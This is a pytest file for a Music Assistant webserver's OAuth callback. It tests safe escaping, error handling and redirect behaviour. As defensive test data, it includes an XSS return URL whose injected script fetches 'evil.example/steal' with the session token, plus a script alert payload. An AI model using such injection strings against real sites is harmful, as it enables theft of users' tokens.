"""Tests for the webserver OAuth callback."""

from __future__ import annotations

from unittest.mock import AsyncMock, patch
from urllib.parse import quote

import pytest
from aiohttp import web
from aiohttp.test_utils import make_mocked_request
from music_assistant_models.auth import User, UserRole

from music_assistant.controllers.webserver.controller import WebserverController
from music_assistant.controllers.webserver.helpers.auth_providers import AuthResult
from music_assistant.controllers.webserver.helpers.login_flow import AuthTransport
from music_assistant.helpers.json import json_dumps
from music_assistant.helpers.redirect_validation import build_code_redirect_url
from music_assistant.mass import MusicAssistant


async def test_auth_callback_serializes_script_values_safely(
    mass_minimal: MusicAssistant,
) -> None:
    """OAuth callback values cannot break out of their JavaScript string literals."""
    token = "LOCAL_TEST_TOKEN"
    return_url = (
        "https://my.home-assistant.io/'</script><script>"
        "fetch('https://evil.example/steal?t='+token)</script>\"\u2028\u2029"
    )
    webserver = WebserverController(mass_minimal)
    mass_minimal.webserver = webserver
    request = make_mocked_request(
        "GET",
        "/auth/callback?code=fakecode&state=fakestate&iss=https%3A%2F%2Fidp.example",
        app=web.Application(),
    )

    handle_oauth_callback = AsyncMock(
        return_value=AuthResult(
            success=True,
            user=User(user_id="test", username="test", role=UserRole.USER),
            return_url=return_url,
            provider_id="homeassistant",
        )
    )
    create_token = AsyncMock(return_value=token)
    with (
        patch.object(webserver.auth, "handle_oauth_callback", new=handle_oauth_callback),
        patch.object(webserver.auth, "create_token", new=create_token),
    ):
        response = await webserver._handle_auth_callback(request)

    handle_oauth_callback.assert_awaited_once_with("fakecode", "fakestate", "https://idp.example")
    create_token.assert_awaited_once_with(
        handle_oauth_callback.return_value.user, "OAuth (homeassistant)"
    )

    redirect_url = build_code_redirect_url(return_url, token)
    safe_redirect_url = (
        json_dumps(redirect_url)
        .replace("&", "\\u0026")
        .replace("<", "\\u003c")
        .replace(">", "\\u003e")
        .replace("\u2028", "\\u2028")
        .replace("\u2029", "\\u2029")
    )
    assert response.status == 200
    assert response.text is not None
    assert f"const redirectUrl = {safe_redirect_url};" in response.text
    assert f"const token = {json_dumps(token)};" in response.text


@pytest.mark.parametrize("known_state", [True, False])
async def test_auth_callback_idp_error_consumes_state(
    mass_minimal: MusicAssistant, known_state: bool
) -> None:
    """An error from the identity provider ends the sign-in without exchanging a code."""
    webserver = WebserverController(mass_minimal)
    mass_minimal.webserver = webserver
    pending = webserver.auth.pending_logins.start(
        "homeassistant",
        AuthTransport.DIRECT,
        "http://localhost:8095/auth/callback",
        "verifier",
        return_url="http://localhost:8095/",
    )
    state = pending.state if known_state else "unknown-state"
    error = quote("<script>alert(1)</script>", safe="")
    request = make_mocked_request(
        "GET",
        f"/auth/callback?error={error}&error_description={error}&code=fakecode&state={state}",
        app=web.Application(),
    )

    handle_oauth_callback = AsyncMock()
    create_token = AsyncMock(return_value="LOCAL_TEST_TOKEN")
    with (
        patch.object(webserver.auth, "handle_oauth_callback", new=handle_oauth_callback),
        patch.object(webserver.auth, "create_token", new=create_token),
    ):
        response = await webserver._handle_auth_callback(request)

    handle_oauth_callback.assert_not_awaited()
    create_token.assert_not_awaited()
    assert response.status == 400
    assert response.text is not None
    assert "<script>" not in response.text
    # a known sign-in leads back to where it was started, any other to the server itself
    assert ('href="http://localhost:8095/"' in response.text) is known_state
    assert ('href="/"' in response.text) is not known_state
    # only the sign-in named by the state is consumed
    assert (webserver.auth.pending_logins.pop(pending.state) is None) is known_state


async def test_auth_callback_keeps_placeholders_of_an_address_as_text(
    mass_minimal: MusicAssistant,
) -> None:
    """A placeholder in the return URL is not filled in, on the page that asks and on an error."""
    return_url = "https://other.example.com/{TOKEN}/{MESSAGE}/{REDIRECT_URL}"
    webserver = WebserverController(mass_minimal)
    mass_minimal.webserver = webserver
    request = make_mocked_request(
        "GET", "/auth/callback?code=fakecode&state=fakestate", app=web.Application()
    )
    user = User(user_id="test", username="test", role=UserRole.USER)
    pages = []
    for result in (
        AuthResult(success=True, user=user, return_url=return_url, provider_id="homeassistant"),
        AuthResult(success=False, error="The reason", return_url=return_url),
    ):
        with (
            patch.object(
                webserver.auth, "handle_oauth_callback", new=AsyncMock(return_value=result)
            ),
            patch.object(webserver.auth, "create_token", new=AsyncMock(return_value="TOKEN")),
        ):
            response = await webserver._handle_auth_callback(request)
        pages.append(response.text or "")

    assert f'href="{return_url}?code=TOKEN"' in pages[0]
    assert f'href="{return_url}"' in pages[1]


async def test_auth_callback_idp_error_without_state(mass_minimal: MusicAssistant) -> None:
    """An error without a state is answered with the error page."""
    webserver = WebserverController(mass_minimal)
    mass_minimal.webserver = webserver
    request = make_mocked_request(
        "GET", "/auth/callback?error=access_denied", app=web.Application()
    )
    response = await webserver._handle_auth_callback(request)
    assert response.status == 400
    assert response.text is not None
    assert "Sign-in failed" in response.text
    assert "access_denied" not in response.text
